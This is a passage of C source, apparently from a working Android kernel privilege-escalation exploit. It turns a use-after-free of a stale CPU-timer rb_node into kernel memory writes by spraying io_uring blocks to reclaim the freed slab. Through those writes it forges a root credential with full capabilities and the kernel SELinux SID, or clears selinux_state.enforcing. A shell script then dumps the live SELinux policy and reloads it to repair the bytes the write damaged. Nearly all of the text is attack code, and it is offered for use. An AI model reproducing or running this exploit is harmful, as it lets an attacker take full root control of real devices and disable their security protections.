     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0, hit = 0;
    int free_cpu = -1;
    int owner_logged = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    /* V is captured; from here only page events matter. */
    kmem_alloc_event(0);
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            kill_target_group(T);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= g_victim_idx)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        kill_target_group(T);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[g_victim_idx];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    /* Page that actually contains the stale rb_node (V + 0x78).  The reclaim
     * is an order-1 io_uring block, so both halves of the slab are covered.
     * No page0/page1 preference: the W1 fake tree occupies 0x00..0xd8 of the
     * slab, and the later `off < 0xf0` check already drops the only victims
     * that could overlap it; the ownership oracle verifies the whole slab. */
    node_pfn = pfn + (((V & 0xfff) + g_prof.kitimer_cpu_node) >> 12);
    /* The child is paused with all its timers allocated; make the partial
     * slabs now so the victim slab can be discarded when it empties. */
    pad_partial_late();
    g_slide = site0 - g_prof.timer_alloc_site;
    if (rel)
        target = rel->base + g_slide + rel->off;

    {
        size_t off = (size_t)((V & 0x1fff) + g_prof.kitimer_cpu_node);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            kill_target_group(T);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            size_t coff = off + CRED_FAKE_SHIFT;
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (coff + g_prof.cred_size > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx coff=%#zx; "
                     "retryable\n", tag, off, coff);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                kill_target_group(T);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= coff || coff + g_prof.cred_size <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                kill_target_group(T);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            build_payload(payload, off,
                          V + g_prof.kitimer_cpu_node + CRED_FAKE_SHIFT, target);
            /*
             * Do NOT try to shorten cleanup_timerqueue() here.  The walk
             * erases the fake cred C after A and leaves C's first word equal
             * to its own address, i.e. cred->usage = low32(C) and
             * uid = high32(C).  That huge usage is what keeps __put_cred()
             * from ever running on this page-local cred: with usage 0 (a
             * "clean" single-erase payload) the refcount underflows and a
             * later put can free/free_cred a pointer inside the io_uring
             * block, which panics during ksud late-load (measured
             * 2026-11-01 14:25 / 14:31).
             */
            /*
             * 5.15 BTF cred layout (verified against this kernel's own BTF):
             *   usage 0x0 uid 0x4 gid 0x8 suid 0xc sgid 0x10 euid 0x14
             *   egid 0x18 fsuid 0x1c fsgid 0x20 securebits 0x24
             *   cap_inh 0x28 cap_prm 0x30 cap_eff 0x38 cap_bset 0x40
             *   cap_amb 0x48 keyrings 0x50..0x70 security 0x78 user 0x80
             *   user_ns 0x88 ucounts 0x90 group_info 0x98
             *
             * The cred starts at node+CRED_FAKE_SHIFT, not at node: the
             * rb_node's three words (parent colour, right, left) then all
             * sit before cred+0x0.  rb_erase() still writes pc to
             * task->cred and rb_change_child() still stores target at
             * cred+0x8 (gid/suid, unused), but uid/euid/fsuid/fsgid are
             * the zero payload bytes.  No second zero plant is needed.
             *
             * The values below are init_cred's own image, read out of this
             * kernel's vmlinux: cap_inheritable 0, cap_permitted =
             * cap_effective = cap_bset = 0x1ffffffffff (41 bits, below the
             * 2^41 ceiling vr.ko enforces), cap_ambient 0, user =
             * ext_root_user, user_ns/ucounts/group_info = the real init_*
             * objects.  security points at a page-local blob carrying the
             * kernel SID because init_cred's blob address is only filled in
             * at boot and is not known here.
             */
            /*
             * All five sets carry FULLCAP: inheritable and ambient must be
             * equal to permitted so cap_bprm_creds_from_file()'s
             * "ambient subset of inheritable & permitted" check holds (it
             * BUGs otherwise), and so P'(permitted)/P'(effective) survive a
             * non-root execve through the ambient set.
             */
            *(unsigned long long *)(payload + coff + g_prof.cred_cap_inheritable) = FULLCAP;
            *(unsigned long long *)(payload + coff + g_prof.cred_cap_permitted) = FULLCAP;
            *(unsigned long long *)(payload + coff + g_prof.cred_cap_effective) = FULLCAP;
            *(unsigned long long *)(payload + coff + g_prof.cred_cap_bset) = FULLCAP;
            *(unsigned long long *)(payload + coff + g_prof.cred_cap_ambient) = FULLCAP;
            /*
             * The erase turns the cred's first word into the cred pointer
             * itself, so uid becomes high32(cred).  Leave uid at 0 in the
             * payload (it may or may not be overwritten), and set euid to the
             * same high32 value: cs_isroot() early-outs when uid and euid are
             * both non-zero, and if the word was not clobbered (uid 0) the
             * deep path still sees user+0x50 == uid.  Either way the child
             * survives its first kmem allocation.
             */
            *(unsigned int *)(payload + coff + g_prof.cred_euid) =
                (unsigned int)((V + g_prof.kitimer_cpu_node + CRED_FAKE_SHIFT)
                               >> 32);
            *(unsigned long long *)(payload + coff + g_prof.cred_security) =
                page + blob; /* security */
            /*
             * vr.ko's check for uid/euid 0 requires [cred->user + 0x50] ==
             * uid.  The real structs both fail it at runtime: root_user+0x50
             * is 1 and ext_root_user+0x50 becomes the uidhash chain pointer
             * once the kernel hashes it (the vmlinux image still shows 0, so
             * only the on-device test tells).  Point cred->user at a
             * page-local struct user instead: refcount at +0x0 keeps
             * get_uid/put_uid harmless and +0x50 is always 0.
             */
            {
                static const size_t ucand[] = {0x1e00, 0x1800, 0x1000,
                                               0x800, 0x100, 0x0};
                size_t user_off = 0;
                int ufit = 0;

                /*
                 * Pick a slot that overlaps neither the forged cred
                 * [coff, coff+g_prof.cred_size) nor the SELinux blob
                 * [blob, blob+0x40).
                 */
                for (size_t i = 0; i < sizeof(ucand) / sizeof(ucand[0]); i++)
                {
                    size_t u = ucand[i];

                    if (u + 0x60 > 0x2000)
                        continue;
                    if (u < coff + g_prof.cred_size && coff < u + 0x60)
                        continue;
                    if (u < blob + 0x40 && blob < u + 0x60)
                        continue;
                    user_off = u;
                    ufit = 1;
                    break;
                }
                if (!ufit)
                    user_off = (blob <= 0x100) ? 0x1000 : 0x0;
                *(unsigned long long *)(payload + coff + g_prof.cred_user) =
                    page + user_off; /* user */
                *(unsigned int *)(payload + user_off + 0x00) = 0x1000;
                /* vr compares this word with cred->uid, which is 0. */
                *(unsigned int *)(payload + user_off + 0x50) = 0u;
            }
            *(unsigned long long *)(payload + coff + g_prof.cred_user_ns) =
                g_prof.init_user_ns + g_slide;
            if (g_prof.has_ucounts && g_prof.cred_ucounts)
                *(unsigned long long *)(payload + coff + g_prof.cred_ucounts) =
                    g_prof.init_ucounts + g_slide;
            *(unsigned long long *)(payload + coff + g_prof.cred_group_info) =
                g_prof.init_groups + g_slide;
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF + 4) =
                SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred node_off=%#zx cred_off=%#zx "
                 "blob=%#zx sec=%#llx\n",
                 tag, off, coff, blob, page + blob);
        }
        else
        {
            if (mode == 0)
            {
                /* Plain zero write: rb_parent(pc) == 0, so rb_erase()
                 * stores 0 at the target and leaves the dying task's
                 * timerqueue root pointing at it (freed with the task).
                 * This must stay separate from the pointer modes below:
                 * writing the payload page address to
                 * __tracepoint_sys_exit+0x40 replaces the tracepoint's
                 * funcs pointer with a bogus function table and panics the
                 * kernel at the next syscall exit. */
                build_payload(payload, off, 0ULL, target);
            }

            if (mode == 4 || mode == 5)
            {
            /* Both pointer modes write the payload page's own direct-map
             * address, so rb_erase()'s parent stays inside the payload page
             * and nothing dereferences a stray pointer.  They differ only in
             * where the address lands:
             *
             *   mode 4 -> selinux_state+0: enforcing=0 (byte0, the page is
             *     8K aligned), checkreqprot=(P>>8)&0xff (bit0 always 0),
             *     initialized=(P>>16)&0xff, policycap[0..4] from the upper
             *     address bytes.  +8/+9 (nnp_nosuid_transition,
             *     genfs_seclabel_symlinks) are NOT touched, so an intact
             *     nnp survives.
             *   mode 5 -> selinux_state+2 (repair): writes P|3, so
             *     initialized=0x03 and +8/+9=0xff, i.e. nnp true.
             *
             * selinux_state.initialized and policycap[] are bools and the
             * kernel tests their bit 0 (ldarb/tbnz in
             * security_policycap_supported and check_nnp_nosuid).  An even
             * byte2 clears initialized, and while it is 0
             * selinux_inode_init_security() returns -EOPNOTSUPP, so every
             * inode created until the mode-5 repair lands is left without a
             * security.selinux xattr and later resolves to u:r:kernel:s0.
             * Reject these pages before arming the write and retry with
             * another page: an even byte 2 clears initialized and breaks
             * every subsequent SID lookup.  If no odd page shows up the
             * plant is dropped without touching selinux_state. */
            unsigned long long p = V & ~0x1fffULL;
            unsigned int b2 = (unsigned int)((p >> 16) & 0xff);
            unsigned long long what = (mode == 5) ? (p | 3ULL) : p;

            if (off < 0xf0 || (mode == 4 && (b2 & 1) == 0))
            {
                logf("[!] plant%d W%d p=%#llx byte2=%#x off=%#zx%s; retry\n",
                     tag, mode, p, b2, off,
                     (mode == 4 && (b2 & 1) == 0) ? " even" : "");
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                kill_target_group(T);
                free(payload);
                payload = NULL;
                g_nfill_bias++;
                res->retry = 1;
                return;
            }
            build_payload(payload, off, what, target);
            build_w1_tree(payload, p, V + g_prof.kitimer_cpu_node);
            res->w = what;
            logf("[+] plant%d W%d what=%#llx byte2=%#x\n", tag, mode, what,
                 (unsigned int)((what >> 16) & 0xff));
            }
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/32 base=%#llx\n",
             tag, V, V + g_prof.kitimer_cpu_node, pfn, slab_pfn, g_slide, nrec, slab_own,
             g_base);
    }

    /*
     * Reclaim uses order-1 io_uring blocks: the removed socket spray could
     * not carry the 8 KB slab image at slab-relative offsets, and its
     * kmalloc-4k slabs (order 3) split the freed blocks we want to catch.
     */
    logf("[+] plant%d io_uring-only reclaim\n", tag);
    siginfo_t si;
    {
        pthread_t rth[6];
        struct rd_arg rarg[6];
        int rth_ok[6] = {0};

        /*
         * Empty every ring before the child can die.  The victim slab is
         * already allocated here, so no page_free whose extent covers
         * slab_pfn can exist yet; anything still buffered is a stale record
         * from the calibration/pad phase and must not be read as "the slab
         * just got discarded".  Draining at loop start instead would be too
         * late: an RCU callback that beats the diagnostics would be
         * swallowed and the window would never open.
         */
        long drained = 0;

        for (int dc = 0; dc < 8; dc++)
        {
            long md = read_fd(g_rawfd[dc], raw, 32u << 20);

            if (md > 0)
                drained += md;
        }
        g_own_seen = 0;
        g_foreign_seen = 0;
        logf("[+] plant%d rings drained before exec (%ld bytes)\n", tag,
             drained);
        atomic_store(&g_rd_run, 1);
        for (int i = 0; i < 6; i++)
        {
            rarg[i].pid = (int)T;
            rarg[i].cpu = (g_cpu + 1 + i) & 7;
            if (!pthread_create(&rth[i], NULL, proc_reader, &rarg[i]))
                rth_ok[i] = 1;
        }
        if (g_timer_go_w >= 0)
        {
            if (write(g_timer_go_w, "x", 1) != 1)
                logf("[-] timer go failed\n");
            close(g_timer_go_w);
            g_timer_go_w = -1;
        }
        logf("[+] plant%d go sent, waiting zombie\n", tag);

        if (wait_zombie(T, &si))
        {
            atomic_store(&g_rd_run, 0);
            for (int i = 0; i < 6; i++)
                if (rth_ok[i])
                    pthread_join(rth[i], NULL);
            trace_stop();
            logf("[-] plant%d no zombie; holding child\n", tag);
            if (V)
                record_held((int)T, V + g_prof.kitimer_cpu_node);
            kill_target_group(T);
            g_held++;
            return;
        }
        atomic_store(&g_rd_run, 0);
        for (int i = 0; i < 6; i++)
            if (rth_ok[i])
                pthread_join(rth[i], NULL);
        logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
             tag, T, etid, si.si_code, si.si_status);
    }
    slab_usage("post-zombie");
    {
        char comm[64];
        char lb[32] = {0};
        int done = target_exec_done(T, comm, sizeof(comm));
        int lf = open("/data/local/tmp/98260_lockcnt", O_RDONLY);

        if (lf >= 0)
        {
            int ln = (int)read(lf, lb, sizeof(lb) - 1);

            close(lf);
            if (ln > 0)
            {
                lb[ln] = 0;
                lb[strcspn(lb, "\n")] = 0;
            }
        }
        logf("[+] plant%d comm=%s exec_done=%d lockcnt=%s\n", tag, comm,
             done, lb[0] ? lb : "?");
        /* execve() completed: begin_new_exec() dequeued the CPU timer
         * normally, so there is no stale node and reaping is safe.  Do not
         * fall through to the reclaim loop -- it can only time out and park
         * a zombie that does not hold anything. */
        if (done || !strcmp(comm, "exe"))
        {
            logf("[!] plant%d exec succeeded; no UAF, retry\n", tag);
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            kill_target_group(T);
            free(payload);
            res->retry = 1;
            return;
        }
        {
            struct stat cst;
            char cb[32] = {0};
            int cf = open("/data/local/tmp/98260_crash", O_RDONLY);
            int cpid = 0, alive = 0, core_ok;

            if (cf >= 0)
            {
                int cn = (int)read(cf, cb, sizeof(cb) - 1);

                close(cf);
                if (cn > 0)
                    cpid = atoi(cb);
            }
            if (cpid > 0)
            {
                char pp[64];

                snprintf(pp, sizeof(pp), "/proc/%d", cpid);
                alive = access(pp, F_OK) == 0;
            }
            core_ok = stat("/data/local/tmp/core", &cst) == 0;
            logf("[+] plant%d crasher=%d alive=%d core=%d size=%lld\n", tag,
                 cpid, alive, core_ok,
                 core_ok ? (long long)cst.st_size : 0LL);
        }
        if (access("/data/local/tmp/98260_exec_ran", F_OK) == 0)
        {
            int st = 0;

            /* The new image reached userspace, so begin_new_exec() finished
             * and posix_cpu_timers_exit() dequeued the node normally.  Reap
             * and retry; there is nothing stale to reclaim. */
            trace_stop();
            kill_target_group(T);
            waitpid(T, &st, 0);
            logf("[-] plant%d exec reached userspace; retryable\n", tag);
            res->retry = 1;
            free(payload);
            return;
        }
    }
    slab_usage("post-drop");
    if (si.si_code == CLD_EXITED)
        logf("[!] plant%d zombie exited status=%d with no userspace marker; "
             "in-exec death\n", tag, si.si_status);
    {
        pthread_t pth[8];
        struct ps_arg parg[8];
        int pth_ok[8] = {0};
        int c;

        /* allocate the shared fd/map arrays before the threads race */
        (void)ur_spray(payload, 128, 0);
        atomic_store(&g_ps_run, 1);
        g_ur_budget = g_ur_max / 2;
        for (c = 0; c < 8; c++)
        {
            parg[c].pat8k = payload;
            parg[c].cpu = c;
            parg[c].mode = 3;
            atomic_store(&g_ps_tid[c], -1);
            atomic_store(&g_cpu_burst[c], 0);
            atomic_store(&g_cpu_burst_done[c], 0);
            if (!pthread_create(&pth[c], NULL, ps_thread, &parg[c]))
                pth_ok[c] = 1;
        }
        logf("[+] plant%d per-cpu spray threads up\n", tag);
    /*
     * exit_itimers() queues the RCU frees and the discard lands ~80 ms
     * later on this build.  Reacting to the mm_page_free record is already
     * too late: __free_one_page() merges the block with its buddy inside
     * the same call, and the merged block goes to the head of that order's
     * list, where any system allocation can take it first.
     *
     * So the ring blocks are allocated continuously from the moment the
     * zombie exists, mixing order-1 (unmerged), order-2 (the usual merge
     * with the earlier neighbour slab) and the occasional order-4.  The
     * free lands in the middle of this stream and the next request of the
     * right order picks it up at the list head.  Each round drains the
     * trace, so a hit is detected while the page is still ours.
     */
    long t1 = now_ms();
    long free_at = -1;
    {
        int round = 0;
        int burst_n = 0;
        long last_burst = 0;

        while (!hit && g_ur_n < g_ur_max && now_ms() - t1 < 3000)
        {
            /* Before the victim slab is discarded every io_uring block is
             * memlock-charged (64 MB per uid) and useless: the freed slab
             * goes to the freeing CPU's order-1 PCP list, and only an
             * order-1 request on that CPU can take it.  Keep the whole
             * budget for the burst right after the free record. */
            if (free_seen)
            {
                /* Only the worker on the ring CPU can pop the order-1..3 PCP
                 * entries; the main thread's mixed-order trickle just burns
                 * the 64 MB memlock budget.  Re-arm the worker at a bounded
                 * rate instead, leaving the rest for the ladder. */
                if (burst_n < 32 && now_ms() - last_burst >= 60)
                {
                    atomic_store(&g_cpu_burst[free_cpu], 1);
                    last_burst = now_ms();
                    burst_n++;
                }
            }
            else
            {
                usleep(50);
            }
            round++;
            for (int ci = 0; ci < 8 && !hit; ci++)
            {
                int cpu = (ci + g_cpu) & 7;

                long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

                if (m <= 0)
                    continue;
                if (!free_seen && scan_page_free(raw, (size_t)m, slab_pfn))
                {
                    free_seen = 1;
                    free_at = now_ms();
                    free_cpu = cpu;
                    /* Wake the worker on the CPU whose ring carried the
                     * free record: the discarding RCU callback runs there,
                     * so the order-1 PCP list that holds the slab belongs
                     * to that CPU and no other. */
                    atomic_store(&g_cpu_burst[cpu], 1);
                    g_ur_budget = g_ur_max;
                    logf("[+] plant%d victim slab free at +%ldms (round %d "
                         "ring cpu%d rec=%#llx/%u slab=%#llx %s)\n",
                         tag, free_at - t1, round, cpu, g_free_pfn,
                         g_free_order, slab_pfn,
                         (g_free_pfn == slab_pfn && g_free_order == 1)
                             ? "exact" : "merged/fp");
                    /* The small orders are the worker's; the main thread
                     * (pinned to g_cpu) spends the rest of the memlock
                     * budget on the buddy lists, in case the PCP drained
                     * and coalesced the slab into a larger block. */
                    {
                        static const int lad[][2] = {
                            {128, 64}, {256, 24}, {512, 12},
                        };
                        char lbuf[192];
                        int off = 0;

                        for (unsigned li = 0;
                             li < sizeof(lad) / sizeof(lad[0]) && !hit; li++)
                        {
                            int got = ur_spray(payload, lad[li][0], lad[li][1]);

                            off += snprintf(lbuf + off, sizeof(lbuf) - off,
                                            "%d:%d ", lad[li][0], got);
                            if (got <= 0)
                                continue;
                            offer_ring(free_cpu, raw, 32u << 20, node_pfn,
                                       slab_pfn);
                            if (g_cpu != free_cpu)
                                offer_ring(g_cpu, raw, 32u << 20, node_pfn,
                                           slab_pfn);
                            if (g_own_seen && !g_foreign_seen &&
                                confirm_own(raw, node_pfn, slab_pfn))
                                hit = 1;
                        }
                        logf("[+] plant%d ladder %s hit=%d\n", tag, lbuf, hit);
                    }
                    if (!hit)
                    {
                        /* The first burst can lose the page to a system
                         * order-1 allocation; the victim may also sit deeper
                         * in the PCP list than one burst reaches.  Wake the
                         * same worker for a second pass and scan again. */
                        atomic_store(&g_cpu_burst[free_cpu], 1);
                        usleep(2000);
                        offer_ring(free_cpu, raw, 32u << 20, node_pfn,
                                   slab_pfn);
                        if (g_cpu != free_cpu)
                            offer_ring(g_cpu, raw, 32u << 20, node_pfn,
                                       slab_pfn);
                        if (g_own_seen && !g_foreign_seen &&
                            confirm_own(raw, node_pfn, slab_pfn))
                            hit = 1;
                        logf("[+] plant%d burst2 hit=%d foreign=%d\n", tag,
                             hit, g_foreign_seen);
                    }
                }
                if (free_seen && !owner_logged)
                {
                    unsigned aord = 0;
                    int apid = -1;
                    unsigned long long apfn = 0;

                    if (scan_page_alloc_any(raw, (size_t)m, node_pfn, &aord,
                                            &apid, &apfn))
                    {
                        logf("[+] plant%d first owner order=%u pid=%d "
                             "apfn=%#llx ours=%d\n", tag, aord, apid, apfn,
                             apid == g_ur_tid);
                        owner_logged = 1;
                    }
                }
                {
                    int ow = scan_page_alloc_ours(raw, (size_t)m, node_pfn,
                                                  slab_pfn);

                    if (ow > 0)
                        g_own_seen = 1;
                    else if (ow < 0)
                        g_foreign_seen = 1;
                    if (g_own_seen && !g_foreign_seen &&
                        confirm_own(raw, node_pfn, slab_pfn))
                        hit = 1;
                }
            }
            if (free_seen && !hit && now_ms() - free_at > 1500)
                break;
        }
        logf("[+] plant%d reclaim free_seen=%d hit=%d ur=%d rounds=%d "
             "after %ldms\n",
             tag, free_seen, hit, g_ur_n, round, now_ms() - t1);
        if (!hit && free_seen)
        {
            unsigned order = 0;
            int apid = -1;
            unsigned long long apfn = 0;

            for (int cpu = 0; cpu < 8 && apid < 0; cpu++)
            {
                long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

                if (m > 0)
                    (void)scan_page_alloc_any(raw, (size_t)m, node_pfn,
                                              &order, &apid, &apfn);
            }
            logf("[+] plant%d pfn owner order=%u pid=%d apfn=%#llx\n", tag,
                 order, apid, apfn);
        }
    }
    atomic_store(&g_ps_run, 0);
    for (int c = 0; c < 8; c++)
        if (pth_ok[c])
            pthread_join(pth[c], NULL);
    logf("[+] plant%d spray threads joined ur=%d\n", tag, g_ur_n);
    }
    trace_stop();

    /*
     * The stale node exists whenever execve() failed after the TID exchange
     * (no exec_ran marker).  Reaping it without owning the page walks
     * whatever now lives there -- a retained slab may have handed the object
     * to another timer, and foreign contents panic the kernel (observed).
     * Only reap when the spray proved ownership of the node page.
     */
    if (!hit)
    {
        if (V)
            record_held((int)T, V + g_prof.kitimer_cpu_node);
        if (!g_keep_ur)
            ur_release();
        g_held++;
        /*
         * Keep the zombie (nothing walks its timer queue until it is
         * reaped) and retry with a fresh plant.  The discard becomes
         * visible only once the block reaches the buddy allocator, and how
         * far it merges depends on the physical neighbourhood: when the
         * adjacent slabs are free too the block coalesces to the top order,
         * which no io_uring request (max order 9) can reach.  Another plant
         * allocates different slab pages, so retrying is the cheapest way
         * to get a neighbourhood that stops merging at order 1..3.
         */
        logf("[!] plant%d stale node page not reclaimed; zombie kept, "
             "retrying held=%d\n", tag, g_held);
        /*
         * Rotate the filler count so the next plant targets a different slab
         * region.  Whether the discarded block stops merging low (catchable)
         * or coalesces to the top order (lost) depends on the physical
         * neighbourhood of the victim slab, so retrying the same index is the
         * worst possible choice.
         */
        g_nfill_base += 137;
        if (g_nfill_base > 2600)
            g_nfill_base = 512;
        res->retry = 1;
        res->ok = 0;
        return;
    }

    usleep(1000);
    slab_usage("pre-reap");
    int st = 0;
    waitpid(T, &st, 0);
    kill_target_group(T);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->ok = hit;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : (mode == 4 ? "ptr"
                               : (mode == 5 ? "init" : "zero")),
         target);
    /* The stale node is gone once release_task() ran.  For the fake-cred
     * endgame the ring block holding the fake cred page must stay alive until
     * the child execs, so only release it on a miss. */
    if (mode != 2 || !hit)
    {
        ur_release();
    }
    else
        logf("[+] plant%d fake cred page held by %d ring blocks\n", tag,
             g_ur_n);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = "caps";
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                /* Inherit the caller's environment: the app passes KSUD (the
                 * ksud copied out of the chosen manager) and the worker that
                 * finally execs ksud is a descendant of this child. */
                extern char **environ;

                execve("/proc/self/exe", av, environ);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
            for (int ci = 0; ci < g_cred_recs && ci < 8; ci++)
                logf("[credrec] idx=%d ptr=%#llx\n", ci, g_cred_ptrs[ci]);
        }
        if (R && task)
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/*
 * Post-W1 policy fixup for PD2254.
 *
 * The 8-byte rb_erase store that flips selinux_state.enforcing also clobbers
 * the policycap bytes at +0x3..+0xa.  selinux_policy_commit() derives every
 * one of those bytes from the policy DB's policycaps ebitmap (disassembly:
 * strb to selinux_state+0x3 .. +0xc at 0xffffffc00898bc50..c278), so loading
 * the live policy back repairs them without touching enforcing.
 *
 * Two details matter here:
 *   - the header's config word (byte 23) needs bits 31/30 set.  This kernel's
 *     policydb_write() only serializes the low three config bits, so a plain
 *     dump reloads with android_netlink_route/getneigh (+0xb/+0xc) cleared
 *     (policydb_read: tbnz #31 -> policydb+4, #30 -> +8; commit copies those
 *     to the state bytes).  OR 0xC0 into byte 23 before loading.
 *   - avc_has_perm guards both /sys/fs/selinux/policy and .../load, so the
 *     fixup only works in the permissive window opened by selwrite, before
 *     ksud replaces the policy pointer with its own.
 *
 * The whole sequence runs in /system/bin/sh:
 * dump, header check, byte 23 |= 0xC0, toybox load_policy (single write) with
 * an 8 s watchdog, then require the policyload counter at status+12 to
 * advance; up to 10 attempts.  Returns 0 on success.
 */
static int selinux_reload_policy(void)
{
    static const char script[] =
        "P=/data/local/tmp/.98260_policy\n"
        "L=/data/local/tmp/98260.log\n"
        "exec >>\"$L\" 2>&1\n"
        "echo \"[caps] fixup: pid=$$ start\"\n"
        "echo 0 > /sys/fs/selinux/checkreqprot 2>/dev/null\n"
        "rc=1\n"
        "i=1\n"
        "while [ $i -le 10 ]; do\n"
        "  echo \"[caps] fixup: attempt $i\"\n"
        "  if cat /sys/fs/selinux/policy >\"$P\" 2>/dev/null; then\n"
        "    H=$(od -An -tx1 -N16 \"$P\" 2>/dev/null | tr -d ' \\n')\n"
        "    if [ \"$H\" = 8cff7cf9080000005345204c696e7578 ]; then\n"
        "      C=$(od -An -tu1 -j23 -N1 \"$P\" 2>/dev/null | tr -d ' ')\n"
        "      if [ -n \"$C\" ]; then\n"
        "        O=$(printf '\\\\0%03o' $((C | 192)))\n"
        "        printf '%b' \"$O\" | dd of=\"$P\" bs=1 seek=23 count=1 "
        "conv=notrunc 2>/dev/null\n"
        "        B=$(od -An -tu4 -j12 -N4 /sys/fs/selinux/status "
        "2>/dev/null | tr -d ' ')\n"
        "        /system/bin/load_policy \"$P\" &\n"
        "        LP=$!\n"
        "        ( sleep 8; kill -9 $LP 2>/dev/null ) &\n"
        "        WP=$!\n"
        "        wait $LP 2>/dev/null\n"
        "        RC=$?\n"
        "        kill $WP 2>/dev/null\n"
        "        A=$(od -An -tu4 -j12 -N4 /sys/fs/selinux/status "
        "2>/dev/null | tr -d ' ')\n"
